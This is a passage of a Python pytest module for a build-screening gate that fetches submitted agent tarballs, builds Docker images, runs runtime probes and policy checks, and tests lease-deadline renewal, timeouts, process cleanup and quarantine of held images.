"""Stable-core tests for bounded artifact, build, health, and teardown behavior."""

from __future__ import annotations

import asyncio
import gzip
import hashlib
import io
import json
import logging
import os
import shutil
import sys
import tarfile
import tempfile
from collections.abc import Callable
from pathlib import Path
from typing import Any
from urllib.parse import parse_qs, urlsplit
from uuid import UUID, uuid4

import httpx
import pytest

from ditto_screener import gate as gate_module
from ditto_screener import tool_catalog_probe
from ditto_screener.config import ScreenerConfig
from ditto_screener.errors import ScreenedImageUploadUnavailable
from ditto_screener.fake_gateway import measure_model_request
from ditto_screener.gate import (
    _MAX_ARCHIVE_MEMBERS,
    _MAX_SCREENED_IMAGE_BYTES,
    BuildGate,
    BuiltImageArtifact,
    LeaseDeadline,
    _detail_tail,
    _docker_infrastructure_failure,
    _format_stage_timings,
    _gateway_call_count,
    _gateway_runtime_env,
    _log_tail,
    _normalized_build_context,
    _prepare_gateway_state,
    _ScreenedImageExportError,
    _ScreenedImageTooLargeError,
    dockerfile_at_root,
    image_binding_advisory,
)
from ditto_screener.l2_review import L2RunResult, L2Usage, LayeredSourceReviewAgent
from ditto_screener.policy import (
    CORE_ONLY_MANIFEST,
    AgenticSourceReviewModule,
    BehavioralOracleModule,
    PolicyContext,
    PolicyEngine,
    PolicyEvidence,
    PolicyManifest,
    ReviewJournal,
    ScreeningDecision,
    ScreeningOutcome,
    SourceReviewObservation,
    core_decision,
    load_policy_engine,
)
from ditto_screener.runtime_verification import runtime_evidence_sha256
from ditto_screening_protocol import (
    SCREENING_POLICY_VERSION,
    ScoredRuntimeEvidenceLease,
)
from ditto_screening_protocol.reason_codes import ReasonCodeClass, reason_code_class

_AGENT = UUID("550e8400-e29b-41d4-a716-446655440000")
_ATTEMPT = UUID("7c5df3f9-3ea7-47ba-92d1-1bbcf4c5f300")
_MINER = "5DhaT8U7LVwnnJNUU8VL1XEipicatoaDVVq7cHo227gogVZm"


async def test_v13_shadow_runtime_observations_record_only_attempt_bound_digests(
    make_config: Callable[..., ScreenerConfig], monkeypatch: pytest.MonkeyPatch
) -> None:
    gate = _gate_with(make_config(), _ok_run([]), tarball=_valid_tar())
    calls = 0
    requests: list[tuple[str, dict[str, object]]] = []

    def gateway_count(_path: str) -> int:
        return calls

    async def request(
        _container: str, url: str, *, payload: dict[str, object], timeout: float
    ) -> tuple[int, str]:
        nonlocal calls
        assert timeout <= 20
        requests.append((url, payload))
        if url.endswith("/seed"):
            return 0, '{"pairs":1,"subjects":0,"links":0}'
        calls += 1
        return 0, '{"final_text":"private synthetic answer"}'

    gate._request_from_sidecar = request  # type: ignore[method-assign]
    monkeypatch.setattr(gate_module, "_gateway_call_count", gateway_count)
    receipts: dict[str, str] = {}

    async def record(code: str, digest: str) -> None:
        receipts[code] = digest

    await gate._run_v13_runtime_observations(
        audit_runtime=gate_module._AuditRuntime(
            harness_base="http://harness:8080",
            gateway_response_token="secret-a",
            oracle_answer="secret-b",
            gateway_state_file="/state/model-called",
            tool_route="route",
            tool_key=b"key",
        ),
        probe_container="gateway",
        attempt_id=_ATTEMPT,
        artifact_sha256="b" * 64,
        image_id="sha256:" + "a" * 64,
        bench_version=13,
        deadline=None,
        record=record,
        include_runs=True,
    )

    assert set(receipts) == {
        "health",
        "ordinary_model_run",
        "tool_selection_run",
        "seed_memory_run",
        "two_user_isolation",
    }
    assert all(len(digest) == 64 for digest in receipts.values())
    assert len(requests) == 7
    assert [url.rsplit("/", 1)[-1] for url, _ in requests] == [
        "run",
        "run",
        "seed",
        "run",
        "seed",
        "run",
        "run",
    ]
    assert requests[1][1]["tool_endpoint"]
    seeded_users = [
        payload["user_id"] for url, payload in requests if url.endswith("/seed")
    ]
    assert len(set(seeded_users)) == 2
    assert "private synthetic answer" not in repr(receipts)


async def test_v13_runtime_observation_stops_at_failed_seed(
    make_config: Callable[..., ScreenerConfig], monkeypatch: pytest.MonkeyPatch
) -> None:
    gate = _gate_with(make_config(), _ok_run([]), tarball=_valid_tar())
    calls = 0

    def gateway_count(_path: str) -> int:
        return calls

    async def request(
        _container: str, url: str, *, payload: dict[str, object], timeout: float
    ) -> tuple[int, str]:
        nonlocal calls
        assert payload and timeout > 0
        if url.endswith("/seed"):
            return 22, "HTTP 500: secret"  # no memory or isolation receipt
        calls += 1
        return 0, '{"final_text":"ok"}'

    gate._request_from_sidecar = request  # type: ignore[method-assign]
    monkeypatch.setattr(gate_module, "_gateway_call_count", gateway_count)
    receipts: list[str] = []

    async def record(code: str, _digest: str) -> None:
        receipts.append(code)

    await gate._run_v13_runtime_observations(
        audit_runtime=gate_module._AuditRuntime(
            harness_base="http://harness:8080",
            gateway_response_token="secret-a",
            oracle_answer="secret-b",
            gateway_state_file="/state/model-called",
            tool_route="route",
            tool_key=b"key",
        ),
        probe_container="gateway",
        attempt_id=_ATTEMPT,
        artifact_sha256="b" * 64,
        image_id="sha256:" + "a" * 64,
        bench_version=13,
        deadline=None,
        record=record,
        include_runs=True,
    )
    assert receipts == ["health", "ordinary_model_run", "tool_selection_run"]


async def test_v13_shadow_semantics_require_tool_and_user_specific_memory(
    make_config: Callable[..., ScreenerConfig],
    monkeypatch: pytest.MonkeyPatch,
    tmp_path: Path,
    caplog: pytest.LogCaptureFixture,
) -> None:
    gate = _gate_with(make_config(), _ok_run([]), tarball=_valid_tar())
    state_file = tmp_path / "model-called"
    (tmp_path / "semantic-events").write_text("")
    calls = 0
    memories: dict[str, str] = {}

    async def request(
        _container: str, url: str, *, payload: dict[str, object], timeout: float
    ) -> tuple[int, str]:
        nonlocal calls
        assert timeout > 0
        if url.endswith("/seed"):
            pairs = payload["pairs"]
            assert isinstance(pairs, list) and isinstance(pairs[0], dict)
            memories[str(payload["user_id"])] = str(pairs[0]["response"])
            return 0, '{"pairs":1,"subjects":0,"links":0}'
        calls += 1
        config = json.loads((tmp_path / "semantic-probe.json").read_text())
        events_file = tmp_path / "semantic-events"
        if config["kind"] == "ordinary":
            assert config["challenge_token"] in str(payload["user_input"])
            with events_file.open("a") as stream:
                stream.write(
                    json.dumps(
                        {"event": "challenge_seen", "probe_id": config["probe_id"]}
                    )
                    + "\n"
                )
        if config["kind"] == "memory":
            with events_file.open("a") as stream:
                for challenge in config["challenges"]:
                    if challenge["challenge_token"] in str(payload["user_input"]):
                        stream.write(
                            json.dumps(
                                {
                                    "event": "challenge_seen",
                                    "probe_id": challenge["probe_id"],
                                }
                            )
                            + "\n"
                        )
        if payload.get("tools"):
            with events_file.open("a") as stream:
                stream.write(
                    json.dumps(
                        {"event": "challenge_seen", "probe_id": config["probe_id"]}
                    )
                    + "\n"
                )
                stream.write(
                    json.dumps({"event": "emitted", "probe_id": config["probe_id"]})
                    + "\n"
                )
                stream.write(
                    json.dumps({"event": "executed", "probe_id": config["probe_id"]})
                    + "\n"
                )
            return 0, json.dumps({"answer": config["result"]})
        if "reference marker" in str(payload.get("user_input")):
            return 0, json.dumps({"answer": memories[str(payload["user_id"])]})
        return 0, json.dumps({"answer": config["response_token"]})

    gate._request_from_sidecar = request  # type: ignore[method-assign]
    monkeypatch.setattr(gate_module, "_gateway_call_count", lambda _path: calls)
    receipts: dict[str, str] = {}

    async def record(code: str, digest: str) -> None:
        receipts[code] = digest

    with caplog.at_level(logging.INFO):
        await gate._run_v13_runtime_observations(
            audit_runtime=gate_module._AuditRuntime(
                harness_base="http://harness:8080",
                gateway_response_token="secret-a",
                oracle_answer="secret-b",
                gateway_state_file=str(state_file),
                tool_route="route",
                tool_key=b"key",
            ),
            probe_container="gateway",
            attempt_id=_ATTEMPT,
            artifact_sha256="b" * 64,
            image_id="sha256:" + "a" * 64,
            bench_version=13,
            deadline=None,
            record=record,
            include_runs=True,
        )

    decisions = [
        record.message
        for record in caplog.records
        if record.message.startswith("v13 shadow semantic")
    ]
    assert len(decisions) == 4
    assert all("status=pass" in message for message in decisions)
    assert len(receipts) == 5
    assert all(len(digest) == 64 for digest in receipts.values())
    assert all(marker not in repr(decisions) for marker in memories.values())


_HELD_FINDING = {
    "prompt_revision": "l3-sol-adversarial-critic-v3",
    "risk_level": "high",
    "confidence": 0.99,
    "categories": ["cross_user_access"],
    "evidence": [],
}


def _court_observation(adjudication: dict[str, object]) -> SourceReviewObservation:
    return SourceReviewObservation(
        ok=False,
        risk_level=None,
        finding_digest="b" * 64,
        categories=("cross_user_access",),
        failure_disposition="inconclusive",
        finding=_HELD_FINDING,
        adjudication=adjudication,
    )


class _FixedReviewer:
    def __init__(self, observation: SourceReviewObservation) -> None:
        self._observation = observation

    async def review(self, *_args: Any, **_kwargs: Any) -> SourceReviewObservation:
        return self._observation


@pytest.mark.parametrize(
    ("policy_version", "observation", "held"),
    [
        pytest.param(
            13,
            _court_observation({"decision": "reject", "reason": "proven breach"}),
            True,
            id="v13-court-reject",
        ),
        pytest.param(
            13,
            _court_observation(
                {"decision": "escalate", "escalation_code": "adjudicator-failed"}
            ),
            True,
            id="v13-court-refusal",
        ),
        pytest.param(
            13,
            _court_observation({"decision": "clear", "reason": "not reachable"}),
            False,
            id="v13-court-clear-awaiting-verification",
        ),
        pytest.param(
            13,
            SourceReviewObservation(
                ok=True,
                risk_level="low",
                finding_digest="a" * 64,
                categories=("none",),
                clearance_certified=False,
            ),
            False,
            id="v13-unadjudicated-hold",
        ),
        pytest.param(
            12,
            _court_observation({"decision": "reject", "reason": "proven breach"}),
            False,
            id="v12-court-reject",
        ),
    ],
)
async def test_v13_court_hold_retains_verified_image_without_passing(
    make_config: Callable[..., ScreenerConfig],
    tmp_path: Path,
    policy_version: int,
    observation: SourceReviewObservation,
    held: bool,
) -> None:
    """Key the held upload on the evidence the real policy engine emits."""
    tarball = _valid_tar()
    gate = _gate_with(make_config(), _ok_run(), tarball=tarball)
    gate._policy = _review_engine()
    gate._source_reviewer = _FixedReviewer(observation)  # type: ignore[assignment]
    held_uploads: list[str] = []
    passing_uploads: list[str] = []

    async def run_and_probe(*_args: Any, **_kwargs: Any) -> tuple[Any, Any]:
        return gate_module._StageResult(True, ""), gate_module._AuditRuntime(
            harness_base="http://harness:8080",
            gateway_response_token="secret-a",
            oracle_answer="secret-b",
            gateway_state_file="/state/model-called",
            tool_route="route",
            tool_key=b"key",
        )

    async def export_image(
        image_id: str, *, image_ref: str, deadline: float | None
    ) -> BuiltImageArtifact:
        assert deadline is None
        path = tmp_path / "held-image.tar"
        path.write_bytes(b"held image")
        return BuiltImageArtifact(
            path=str(path),
            sha256=hashlib.sha256(b"held image").hexdigest(),
            size_bytes=10,
            image_id=image_id,
            image_ref=image_ref,
        )

    async def publish(image: BuiltImageArtifact) -> None:
        passing_uploads.append(image.sha256)

    async def publish_held(image: BuiltImageArtifact) -> None:
        held_uploads.append(image.sha256)

    gate._run_and_probe = run_and_probe  # type: ignore[method-assign]
    gate._export_image = export_image  # type: ignore[method-assign]
    async with gate._client:
        result = await gate.screen(
            agent_id=_AGENT,
            attempt_id=_ATTEMPT,
            bench_version=13,
            miner_hotkey=_MINER,
            sha256=hashlib.sha256(tarball).hexdigest(),
            download_url=_URL,
            policy_version=policy_version,
            publish_image=publish,
            publish_held_image=publish_held,
        )

    assert result.outcome == ScreeningOutcome.QUARANTINE
    assert result.adjudication == observation.adjudication
    assert passing_uploads == []
    assert held_uploads == ([hashlib.sha256(b"held image").hexdigest()] if held else [])
    assert not (tmp_path / "held-image.tar").exists()


def test_lease_deadline_offset_tracks_renewal() -> None:
    parent = LeaseDeadline(100.0)
    child = parent.offset(30)

    parent.renew(200.0)

    assert child.expires_at == 170
    assert float(child) == 170
    assert float(parent) == 200
    assert child < 171
    assert child > 169
    assert 200 - parent == 0
    assert child - 70 == 100
    assert 1 + child == 171
    assert isinstance(child, LeaseDeadline)


def test_nested_offset_delegates_renew() -> None:
    parent = LeaseDeadline(100.0)
    grandchild = parent.offset(30).offset(10)

    grandchild.renew(500.0)

    assert parent.expires_at == 540
    assert grandchild.expires_at == 500


def test_capped_lease_deadline_follows_renewal_up_to_its_cap() -> None:
    parent = LeaseDeadline(100.0)
    capped = parent.cap(250.0)

    parent.renew(200.0)
    assert float(capped) == 200
    parent.renew(300.0)
    assert float(capped) == 250


def test_capped_view_renewal_does_not_extend_shared_lease_past_cap() -> None:
    parent = LeaseDeadline(100.0)
    capped = parent.cap(250.0)

    capped.renew(600.0)

    assert parent.expires_at == 250.0
    assert capped.expires_at == 250.0

    offset_capped = parent.offset(30.0).cap(300.0)
    offset_capped.renew(600.0)
    assert parent.expires_at == 330.0
    assert offset_capped.expires_at == 300.0


async def test_held_image_deadline_follows_renewal(
    make_config: Callable[..., ScreenerConfig], tmp_path: Path
) -> None:
    tarball = _valid_tar()
    gate = _gate_with(make_config(), _ok_run(), tarball=tarball)
    loop = asyncio.get_running_loop()
    lease = LeaseDeadline(loop.time() + 600)
    held = ScreeningDecision(
        outcome=ScreeningOutcome.QUARANTINE,
        detail="source review incomplete",
        manifest_digest="ab" * 32,
        evidence=(PolicyEvidence("adjudication", "source-review-adjudicated", "held"),),
        adjudication={"decision": "reject"},
        policy_version=13,
    )
    uploads: list[str] = []

    async def evaluate(*_args: Any, **_kwargs: Any) -> ScreeningDecision:
        # Leave the held-image export only a sliver past its 30s margin.
        lease.expires_at = loop.time() + gate_module._LEASE_MIN_STAGE_SECONDS + 30.2
        return held

    async def run_and_probe(*_args: Any, **_kwargs: Any) -> tuple[Any, Any]:
        return gate_module._StageResult(True, ""), gate_module._AuditRuntime(
            harness_base="http://harness:8080",
            gateway_response_token="secret-a",
            oracle_answer="secret-b",
            gateway_state_file="/state/model-called",
            tool_route="route",
            tool_key=b"key",
        )

    async def export_image(
        image_id: str, *, image_ref: str, deadline: float | None
    ) -> BuiltImageArtifact:
        await asyncio.sleep(0.3)
        lease.renew(loop.time() + 600)
        assert gate._lease_remaining(deadline) == pytest.approx(570, abs=1)
        path = tmp_path / "held-image.tar"
        path.write_bytes(b"held image")
        return BuiltImageArtifact(
            path=str(path),
            sha256=hashlib.sha256(b"held image").hexdigest(),
            size_bytes=10,
            image_id=image_id,
            image_ref=image_ref,
        )

    async def publish_held(image: BuiltImageArtifact) -> None:
        uploads.append(image.sha256)

    gate._policy.evaluate = evaluate  # type: ignore[method-assign]
    gate._run_and_probe = run_and_probe  # type: ignore[method-assign]
    gate._export_image = export_image  # type: ignore[method-assign]
    async with gate._client:
        result = await gate.screen(
            agent_id=_AGENT,
            attempt_id=_ATTEMPT,
            bench_version=13,
            miner_hotkey=_MINER,
            sha256=hashlib.sha256(tarball).hexdigest(),
            download_url=_URL,
            policy_version=13,
            deadline=lease,
            publish_image=lambda _image: asyncio.sleep(0),
            publish_held_image=publish_held,
        )

    assert result.outcome == ScreeningOutcome.QUARANTINE
    assert uploads == [hashlib.sha256(b"held image").hexdigest()]


@pytest.mark.parametrize("replay_probes", [False, True])
async def test_v13_shadow_observation_runs_only_after_policy_decision(
    make_config: Callable[..., ScreenerConfig],
    tmp_path: Path,
    replay_probes: bool,
) -> None:
    tarball = _valid_tar()
    gate = _gate_with(
        make_config(v13_runtime_receipts_mode="shadow"),
        _ok_run(),
        tarball=tarball,
    )
    events: list[str] = []
    original_evaluate = gate._policy.evaluate

    async def evaluate(*args: Any, **kwargs: Any) -> ScreeningDecision:
        events.append("policy")
        return await original_evaluate(*args, **kwargs)

    async def run_and_probe(*_args: Any, **_kwargs: Any) -> tuple[Any, Any]:
        return gate_module._StageResult(True, ""), gate_module._AuditRuntime(
            harness_base="http://harness:8080",
            gateway_response_token="secret-a",
            oracle_answer="secret-b",
            gateway_state_file="/state/model-called",
            tool_route="route",
            tool_key=b"key",
        )

    async def observe(*_args: Any, **kwargs: Any) -> None:
        events.append(f"shadow:{kwargs['include_runs']}")

    async def export_image(
        image_id: str, *, image_ref: str, deadline: float | None
    ) -> BuiltImageArtifact:
        assert deadline is None
        events.append("export")
        path = tmp_path / "image.tar"
        path.write_bytes(b"image")
        return BuiltImageArtifact(
            path=str(path),
            sha256=hashlib.sha256(b"image").hexdigest(),
            size_bytes=5,
            image_id=image_id,
            image_ref=image_ref,
        )

    async def publish_image(_image: BuiltImageArtifact) -> None:
        events.append("publish")

    gate._policy.evaluate = evaluate  # type: ignore[method-assign]
    gate._run_and_probe = run_and_probe  # type: ignore[method-assign]
    gate._run_v13_runtime_observations = observe  # type: ignore[method-assign]
    gate._export_image = export_image  # type: ignore[method-assign]

    async with gate._client:
        decision = await gate.screen(
            agent_id=_AGENT,
            attempt_id=_ATTEMPT,
            bench_version=13,
            miner_hotkey=_MINER,
            sha256=hashlib.sha256(tarball).hexdigest(),
            download_url=_URL,
            build_only=True,
            replay_runtime_probes=replay_probes,
            policy_version=13,
            publish_image=publish_image,
            record_runtime_verification=lambda _code, _digest: asyncio.sleep(0),
        )

    assert decision.outcome == ScreeningOutcome.PASS
    assert events == ["policy", "export", "publish", f"shadow:{replay_probes}"]


async def test_v13_shadow_timeout_does_not_change_decision(
    make_config: Callable[..., ScreenerConfig], monkeypatch: pytest.MonkeyPatch
) -> None:
    tarball = _valid_tar()
    gate = _gate_with(
        make_config(v13_runtime_receipts_mode="shadow"),
        _ok_run(),
        tarball=tarball,
    )
    events: list[str] = []

    async def run_and_probe(*_args: Any, **_kwargs: Any) -> tuple[Any, Any]:
        return gate_module._StageResult(True, ""), gate_module._AuditRuntime(
            harness_base="http://harness:8080",
            gateway_response_token="secret-a",
            oracle_answer="secret-b",
            gateway_state_file="/state/model-called",
            tool_route="route",
            tool_key=b"key",
        )

    async def observe(*_args: Any, **_kwargs: Any) -> None:
        events.append("started")
        try:
            await asyncio.sleep(1)
        finally:
            events.append("cancelled")

    gate._run_and_probe = run_and_probe  # type: ignore[method-assign]
    gate._run_v13_runtime_observations = observe  # type: ignore[method-assign]
    monkeypatch.setattr(gate, "_lease_remaining", lambda _deadline: 30.01)
    async with gate._client:
        decision = await gate.screen(
            agent_id=_AGENT,
            attempt_id=_ATTEMPT,
            bench_version=13,
            miner_hotkey=_MINER,
            sha256=hashlib.sha256(tarball).hexdigest(),
            download_url=_URL,
            build_only=True,
            policy_version=13,
            deadline=asyncio.get_running_loop().time() + 120,
            record_runtime_verification=lambda _code, _digest: asyncio.sleep(0),
        )

    assert decision.outcome == ScreeningOutcome.PASS
    assert events == ["started", "cancelled"]


def test_runtime_receipt_rejects_unbound_evidence() -> None:
    with pytest.raises(ValueError, match="invalid image ID"):
        runtime_evidence_sha256(
            check_code="health",
            artifact_sha256="b" * 64,
            image_id="a" * 64,
            request_sha256s=[],
            response_sha256s=[],
            broker_calls=0,
        )


def test_gateway_state_is_owned_by_worker_and_appendable_by_rootless_uid() -> None:
    state_dir, state_file = _prepare_gateway_state()
    try:
        assert Path(state_dir).stat().st_mode & 0o7777 == 0o711
        assert Path(state_file).stat().st_mode & 0o777 == 0o622
        staged_script = Path(state_dir) / "fake_gateway.py"
        assert (
            staged_script.read_bytes()
            == Path(gate_module.__file__).with_name("fake_gateway.py").read_bytes()
        )
        assert staged_script.stat().st_mode & 0o777 == 0o444
        assert _gateway_call_count(state_file) == 0
        assert (Path(state_dir) / "semantic-events").stat().st_mode & 0o777 == 0o622
    finally:
        shutil.rmtree(state_dir)


def test_gateway_state_uses_the_configured_host_visible_root(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    shared_root = tmp_path / "shared-gateway-state"
    monkeypatch.setenv("SCREENER_GATEWAY_STATE_ROOT", str(shared_root))

    state_dir, state_file = _prepare_gateway_state()
    try:
        assert Path(state_dir).parent == shared_root
        assert Path(state_file).parent == Path(state_dir)
        assert (Path(state_dir) / "fake_gateway.py").is_file()
    finally:
        shutil.rmtree(state_dir)


_URL = "https://storage.test/agent.tar.gz"


def _make_tar(files: dict[str, bytes]) -> bytes:
    buffer = io.BytesIO()
    with tarfile.open(fileobj=buffer, mode="w:gz") as tar:
        for name, data in files.items():
            info = tarfile.TarInfo(name=name)
            info.size = len(data)
            tar.addfile(info, io.BytesIO(data))
    return buffer.getvalue()


def _oci_image_save_archive(
    *, repo_tags: list[str] | None = None
) -> tuple[bytes, str, bytes]:
    layer = _make_tar({"app/ready.txt": b"ready\n"})
    compressed_layer = gzip.compress(layer, mtime=0)
    diff_id = "sha256:" + hashlib.sha256(layer).hexdigest()
    config = json.dumps(
        {
            "architecture": "amd64",
            "os": "linux",
            "rootfs": {"type": "layers", "diff_ids": [diff_id]},
        },
        separators=(",", ":"),
    ).encode()
    config_hex = hashlib.sha256(config).hexdigest()
    layer_hex = hashlib.sha256(compressed_layer).hexdigest()
    manifest = json.dumps(
        [
            {
                "Config": f"blobs/sha256/{config_hex}",
                "RepoTags": repo_tags,
                "Layers": [f"blobs/sha256/{layer_hex}"],
            }
        ],
        separators=(",", ":"),
    ).encode()
    archive = io.BytesIO()
    with tarfile.open(fileobj=archive, mode="w:") as tar:
        for name, payload in (
            ("manifest.json", manifest),
            (f"blobs/sha256/{config_hex}", config),
            (f"blobs/sha256/{layer_hex}", compressed_layer),
        ):
            info = tarfile.TarInfo(name)
            info.size = len(payload)
            tar.addfile(info, io.BytesIO(payload))
    return archive.getvalue(), f"sha256:{config_hex}", layer


def _valid_tar(**overrides: bytes) -> bytes:
    files = {
        "Dockerfile": b"FROM scratch\n",
        "Cargo.toml": b'[package]\nname = "agent"\nversion = "0.1.0"\n',
        "src/main.rs": b"fn main() {}\n",
    }
    files.update(overrides)
    return _make_tar(files)


def _gate_with(
    config: ScreenerConfig,
    run_stub: Callable[..., Any],
    *,
    tarball: bytes,
) -> BuildGate:
    def artifact(request: httpx.Request) -> httpx.Response:
        assert request.url == httpx.URL(_URL)
        return httpx.Response(200, content=tarball)

    client = httpx.AsyncClient(transport=httpx.MockTransport(artifact))
    gate = BuildGate(
        config,
        client,
        policy=PolicyEngine(CORE_ONLY_MANIFEST),
        journal=ReviewJournal(None),
    )
    gate._run = run_stub  # type: ignore[method-assign]
    return gate


def _ok_run(calls: list[list[str]] | None = None) -> Callable[..., Any]:
    async def run(args: list[str], *, stdin: Any = None, **_: Any) -> tuple[int, str]:
        if calls is not None:
            calls.append(args)
        if args[:2] == ["buildx", "build"] and stdin is not None:
            stdin.read()
            _write_iidfile(args)
        if args[:4] == ["image", "inspect", "--format", "{{.Id}}"]:
            return 0, "sha256:" + "34" * 32
        return 0, ""

    return run


def _write_iidfile(args: list[str]) -> None:
    """Emulate Docker BuildKit's immutable image-id output in unit tests."""
    Path(args[args.index("--iidfile") + 1]).write_text("sha256:" + "34" * 32)


async def _screen(  # type: ignore[no-untyped-def]
    gate: BuildGate,
    sha256: str,
    *,
    progress=None,
    build_only=False,
    policy_only=False,
    policy_version=SCREENING_POLICY_VERSION,
    record_archive_verification=None,
    execution_namespace=None,
    deadline=None,
):
    return await gate.screen(
        agent_id=_AGENT,
        attempt_id=_ATTEMPT,
        bench_version=12,
        miner_hotkey=_MINER,
        sha256=sha256,
        download_url=_URL,
        progress=progress,
        build_only=build_only,
        policy_only=policy_only,
        policy_version=policy_version,
        record_archive_verification=record_archive_verification,
        execution_namespace=execution_namespace,
        deadline=deadline,
    )


async def test_timed_out_docker_process_may_exit_before_kill(
    make_config: Callable[..., ScreenerConfig], monkeypatch: pytest.MonkeyPatch
) -> None:
    class ExitedProcess:
        returncode = 1

        async def communicate(self) -> tuple[bytes, None]:
            raise TimeoutError

        def kill(self) -> None:
            raise ProcessLookupError

        async def wait(self) -> int:
            return 1

    async def create_process(*_args: object, **_kwargs: object) -> ExitedProcess:
        return ExitedProcess()

    monkeypatch.setattr(asyncio, "create_subprocess_exec", create_process)
    async with httpx.AsyncClient() as client:
        gate = BuildGate(
            make_config(),
            client,
            policy=PolicyEngine(CORE_ONLY_MANIFEST),
            journal=ReviewJournal(None),
        )
        code, output = await gate._run(["info"], timeout=0.01)

    assert code == 124
    assert output == "[timeout after 0.01s]"


@pytest.mark.parametrize(
    ("lease_seconds", "cap_seconds", "renew", "outcome", "reason_code"),
    [
        (0.15, 2.0, True, ScreeningOutcome.PASS, None),
        (
            0.10,
            2.0,
            False,
            ScreeningOutcome.RETRYABLE_INFRA,
            "docker-build-infrastructure",
        ),
        (
            0.15,
            0.10,
            True,
            ScreeningOutcome.DETERMINISTIC_REJECT,
            "docker-build-timeout",
        ),
    ],
)
async def test_running_build_observes_lease_renewal_and_absolute_cap(
    make_config: Callable[..., ScreenerConfig],
    lease_seconds: float,
    cap_seconds: float,
    renew: bool,
    outcome: ScreeningOutcome,
    reason_code: str | None,
) -> None:
    tarball = _valid_tar()
    gate = _gate_with(
        make_config(docker_bin=sys.executable, build_timeout_seconds=cap_seconds),
        _ok_run(),
        tarball=tarball,
    )
    ok_run = _ok_run()
    loop = asyncio.get_running_loop()
    deadline = LeaseDeadline(loop.time() + 60)
    original_expiry = deadline.expires_at
    build_started = asyncio.Event()

    async def run(args: list[str], **kwargs: Any) -> tuple[int, str]:
        nonlocal original_expiry
        if args[:2] != ["buildx", "build"]:
            return await ok_run(args, **kwargs)
        assert kwargs["timeout"] == cap_seconds
        assert kwargs["deadline"] is deadline
        # Exhaust the short test lease only after ordinary preflight checks.
        deadline.expires_at = loop.time() + lease_seconds
        original_expiry = deadline.expires_at
        build_started.set()
        code, output = await BuildGate._run(
            gate,
            ["-c", "import time; time.sleep(0.3); print('built')"],
            timeout=kwargs["timeout"],
            deadline=kwargs["deadline"],
        )
        if code == 0:
            _write_iidfile(args)
        return code, output

    async def renew_lease() -> None:
        await build_started.wait()
        await asyncio.sleep(0.03)
        deadline.renew(loop.time() + 60)

    gate._run = run  # type: ignore[method-assign]
    renewal = asyncio.create_task(renew_lease()) if renew else None
    try:
        async with gate._client:
            result = await asyncio.wait_for(
                _screen(
                    gate,
                    hashlib.sha256(tarball).hexdigest(),
                    build_only=True,
                    deadline=deadline,
                ),
                timeout=3,
            )
    finally:
        if renewal is not None:
            renewal.cancel()
            await asyncio.gather(renewal, return_exceptions=True)
    assert result.outcome == outcome
    if reason_code is not None:
        assert result.evidence[-1].code == reason_code
    else:
        assert loop.time() > original_expiry
    if outcome == ScreeningOutcome.RETRYABLE_INFRA:
        assert "lease expired during build" in result.detail


async def test_cancelled_docker_command_is_killed_and_reaped(
    make_config: Callable[..., ScreenerConfig], monkeypatch: pytest.MonkeyPatch
) -> None:
    processes: list[asyncio.subprocess.Process] = []
    started = asyncio.Event()
    create_process = asyncio.create_subprocess_exec

    async def capture_process(*args: Any, **kwargs: Any) -> asyncio.subprocess.Process:
        process = await create_process(*args, **kwargs)
        processes.append(process)
        started.set()
        return process

    monkeypatch.setattr(asyncio, "create_subprocess_exec", capture_process)
    async with httpx.AsyncClient() as client:
        gate = BuildGate(
            make_config(docker_bin=sys.executable),
            client,
            policy=PolicyEngine(CORE_ONLY_MANIFEST),
            journal=ReviewJournal(None),
        )
        task = asyncio.create_task(
            gate._run(
                ["-c", "import time; time.sleep(10)"],
                timeout=20,
                deadline=LeaseDeadline(asyncio.get_running_loop().time() + 20),
            )
        )
        await asyncio.wait_for(started.wait(), timeout=2)
        task.cancel()
        with pytest.raises(asyncio.CancelledError):
            await asyncio.wait_for(task, timeout=2)
    assert len(processes) == 1
    assert processes[0].returncode is not None


@pytest.mark.parametrize("marker", ["[lease expired after 1s]", "[timeout after 1s]"])
async def test_docker_output_cannot_forge_a_timeout(
    make_config: Callable[..., ScreenerConfig], marker: str
) -> None:
    async with httpx.AsyncClient() as client:
        gate = BuildGate(
            make_config(docker_bin=sys.executable),
            client,
            policy=PolicyEngine(CORE_ONLY_MANIFEST),
            journal=ReviewJournal(None),
        )
        code, output = await gate._run(
            ["-c", f"import sys; print({marker!r}); sys.exit(124)"], timeout=2
        )
    assert code == 124
    assert output.startswith("Docker command output:")


def test_root_and_log_helpers() -> None:
    assert dockerfile_at_root(["Dockerfile", "src/lib.rs"])
    assert dockerfile_at_root(["./Dockerfile", "Cargo.toml"])
    assert not dockerfile_at_root(["sub/Dockerfile"])
    assert _log_tail("  hi  ") == "hi"
    assert len(_detail_tail("x" * 5000)) == 3900


def test_build_context_normalizes_unportable_archive_owners(tmp_path: Path) -> None:
    source_path = tmp_path / "agent.tar.gz"
    buffer = io.BytesIO()
    with tarfile.open(fileobj=buffer, mode="w:gz") as archive:
        for name, payload in (
            ("Dockerfile", b"FROM scratch\n"),
            ("src/main.py", b"print('ready')\n"),
        ):
            member = tarfile.TarInfo(name)
            member.uid = 197108
            member.gid = 197121
            member.uname = "subordinate-user"
            member.gname = "subordinate-group"
            member.mode = 0o640
            member.mtime = 123456789
            member.size = len(payload)
            archive.addfile(member, io.BytesIO(payload))
    source_path.write_bytes(buffer.getvalue())

    with (
        _normalized_build_context(str(source_path)) as normalized,
        tarfile.open(fileobj=normalized, mode="r:gz") as archive,
    ):
        members = archive.getmembers()
        assert [member.name for member in members] == [
            "Dockerfile",
            "src/main.py",
        ]
        assert all(member.uid == 0 and member.gid == 0 for member in members)
        assert all(not member.uname and not member.gname for member in members)
        assert members[0].mode == 0o640
        assert members[0].mtime == 123456789
        assert archive.extractfile("src/main.py").read() == b"print('ready')\n"


def test_unportable_build_context_owner_is_infrastructure_failure() -> None:
    assert _docker_infrastructure_failure(
        'failed to Lchown "Dockerfile" for UID 197108, GID 197121: '
        "lchownat Dockerfile: invalid argument"
    )


@pytest.mark.parametrize(
    "detail",
    [
        "ERROR: failed to solve: rpc error: code = Unknown desc = no http "
        "response from session for qmxu3s09iqv12evun9jcoq2we",
        "ERROR: failed to solve: no active session for "
        "qmxu3s09iqv12evun9jcoq2we: context deadline exceeded",
        "ERROR: failed to receive status: rpc error: code = Unavailable "
        "desc = error reading from server: EOF",
    ],
)
def test_lost_buildkit_session_is_infrastructure_failure(detail: str) -> None:
    assert _docker_infrastructure_failure(detail)


@pytest.mark.parametrize(
    "detail",
    [
        'ERROR: failed to solve: process "/bin/sh -c cargo build --release '
